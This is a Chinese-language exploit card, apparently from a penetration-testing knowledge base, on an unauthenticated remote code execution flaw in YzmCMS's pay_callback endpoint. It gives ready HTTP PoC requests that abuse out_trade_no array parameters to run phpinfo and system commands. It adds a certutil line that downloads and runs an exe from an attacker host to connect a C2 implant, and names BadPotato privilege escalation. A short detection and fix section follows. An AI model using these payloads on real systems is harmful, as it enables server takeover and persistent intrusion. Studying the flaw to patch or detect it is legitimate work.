---
id: web-php-rce-yzmcms-pay-callback-array-function-call
title: YzmCMS 支付回调 pay_callback 未授权 RCE：out_trade_no 数组 [0]=eq 命中分支后 [2]([1]) 任意函数调用执行 phpinfo/system
type: scenario
domain: web
path: web/php/rce
technique: yzmcms-pay-callback-array-function-call
tags:
- php
- yzmcms
- cms
- rce
- unauth
- callback
- function-call
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1075
  verified_at: '2026-12-11T20:11:46+08:00'
  notes: 已对照原文与图片5-9核对；out_trade_no[0]=eq&[1]=whoami&[2]=system回显nt authority/local service、certutil下载1.exe上线Vshell、BadPotato提权与flag均一致；原文未附接口源码，卡内已注明调用语义由行为验证、以目标版本源码为准；YzmCMS版本原文未给出故未填；未在本地复现
url: /docs/web/php/rce/web-php-rce-yzmcms-pay-callback-array-function-call/
draft: false
kb_aliases:
- YzmCMS 漏洞
- YzmCMS pay_callback RCE
- out_trade_no[0]=eq
- YzmCMS 未授权命令执行
- 支付回调参数数组
---

## 一句话结论

YzmCMS 的支付回调接口 `/pay/index/pay_callback.html` 无需登录即可访问，回调处理逻辑接收 `out_trade_no` 数组参数；提交 `out_trade_no[0]=eq&out_trade_no[1]=<参数>&out_trade_no[2]=<函数名>` 时，数组第 0 位 `eq` 命中比较分支，第 2 位被当作可调用函数名、第 1 位作为其参数执行（等价于 `<函数名>(<参数>)`），把第 2 位换成 `phpinfo`/`system` 即可未授权执行 PHP 函数与系统命令，进而上传 exe 上线 C2、结合土豆提权获取服务器权限。

## 原理

- **入口未鉴权**：支付回调接口面向第三方支付平台回调，通常不做登录校验；YzmCMS 该接口的 URL 形如 `/pay/index/pay_callback.html`，攻击者可直接访问，无需任何会话。
- **参数数组化**：回调业务把 `out_trade_no` 当作数组使用（`$out_trade_no[0]`、`[1]`、`[2]`），参数以 `out_trade_no[0]=...&out_trade_no[1]=...&out_trade_no[2]=...` 的形式提交即可控制数组每个元素。
- **由载荷行为归纳的调用语义**：`[0]=eq` 表示“比较/赋值？”进入某分支，随后 `[2]` 位置作为函数名、`[1]` 位置作为参数被调用——提交 `[1]=1&[2]=phpinfo` 时页面渲染 phpinfo；提交 `[1]=whoami&[2]=system` 时执行 `system('whoami')`。原文未附该接口源码，具体比较逻辑（如 `if ($out_trade_no[0] == 'eq') { $out_trade_no[2]($out_trade_no[1]); }`）以目标版本源码为准，但参数位置语义已被利用结果验证。
- **为什么危害是 RCE**：`phpinfo` 证明任意 PHP 函数可达，`system` 证明任意命令执行；回调接口无鉴权意味着攻击面是互联网可达的。
- **后续链**：命令执行后可用 `certutil -urlcache -split -f` 从攻击者 HTTP 服务下载 exe 并运行，上线 C2；若 Web 进程为 IIS 应用池等低完整性/服务账户，再结合 BadPotato 等土豆家族提权到 SYSTEM。
- **边界**：不同 YzmCMS 版本的 `pay_callback` 路由、参数名与比较逻辑可能变化；若目标对 `out_trade_no` 做类型/白名单校验或禁用危险函数，则需寻找其它分支。

## 触发条件

- 目标为存在该支付回调缺陷的 YzmCMS（原文未给出具体版本号，按“Nday 直接打”描述）。
- `/pay/index/pay_callback.html` 可从网络访问且不需要登录。
- PHP 未禁用 `system` 等命令执行函数（phpinfo 分支不受限，但命令执行受 `disable_functions` 影响）。
- 攻击者可控一个 HTTP 服务用于投递后续 exe（可选）。

## 利用步骤

1. 访问 `http://target/pay/index/pay_callback.html` 确认接口可达（GET/POST 均可尝试）。
2. 验证函数调用：POST `out_trade_no[0]=eq&out_trade_no[1]=1&out_trade_no[2]=phpinfo`，页面出现 PHP Version 即成功。
3. 验证命令执行：`out_trade_no[0]=eq&out_trade_no[1]=whoami&out_trade_no[2]=system`，页面回显当前用户（原文环境返回 `nt authority\local service`）。
4. 上传并运行载荷：本地起 HTTP 服务，依次提交
   - `out_trade_no[0]=eq&out_trade_no[1]=certutil -urlcache -split -f http://attacker/1.exe 1.exe&out_trade_no[2]=system`
   - `out_trade_no[0]=eq&out_trade_no[1]=1.exe&out_trade_no[2]=system`
   使目标下载并运行 exe，上线 C2/Vshell。
5. 低权限时用土豆家族提权（原文随后使用 BadPotato 获取 SYSTEM），抓取 hash 与 flag。
6. 清理上传文件并记录证据。

## PoC

```http
POST /pay/index/pay_callback.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

out_trade_no[0]=eq&out_trade_no[1]=1&out_trade_no[2]=phpinfo
```

```http
POST /pay/index/pay_callback.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

out_trade_no[0]=eq&out_trade_no[1]=whoami&out_trade_no[2]=system
```

```text
# 下载并执行载荷（URL 编码后提交）
out_trade_no[0]=eq&out_trade_no[1]=certutil -urlcache -split -f http://attacker/1.exe 1.exe&out_trade_no[2]=system
out_trade_no[0]=eq&out_trade_no[1]=1.exe&out_trade_no[2]=system
```

原文实测 phpinfo 与 `system('whoami')` 均执行成功，随后 exe 上线、BadPotato 提权并拿到 flag；本卡未在本地复现。

## 变体与关联

- 函数替换：把 `system` 换成 `exec`/`shell_exec`/`passthru`/`assert`/`call_user_func` 等可达函数，或 `[1]` 传完整命令、`[2]` 传执行函数；`disable_functions` 拦截时改用 PHP 文件操作函数写马。
- 参数形态变体：某些版本用 `out_trade_no` 单值或其它回调字段（`trade_no`、`out_trade_no[]`）承载，需按路由源码调整。
- 同类“参数数组 → 函数调用”缺陷：其它支付/回调/API 接口把用户数组直接下标调用（`$a[2]($a[1])`）也可复用同一测试思路。
- 关联：[[web-generic-sqli-yzmcms-order-search-t-type-time-blind]]（同产品 SQL 注入）、[[pentest-privilege-escalation-badpotato-spooler-namedpipe-impersonation]]（后续提权）、[[pentest-c2-redis-weak-password-iis-asp-webshell-sweetpotato]]（Web 低权 getshell 后的土豆链）。
- 边界：无 PHP 函数调用语义、回调签名校验严格、或危险函数全部禁用时不成立。

## 检测与防御

- 修复：回调参数不要以数组形式直接参与函数调用；对 `out_trade_no` 做类型与格式白名单（仅允许字母数字），危险函数禁用或改用白名单映射。
- 加固：支付回调校验签名与来源 IP；不在回调流程中引入用户可控的函数名/回调字段；WAF 拦截 `out_trade_no[`、`out_trade_no%5B` 数组参数与函数名特征。
- 检测：回调接口请求体出现 `out_trade_no[0]=eq` 或数组下标参数；响应出现 phpinfo/命令输出；Web 进程派生 `certutil`、`whoami`、`cmd.exe` 等子进程；对下载 exe 的外联行为告警。
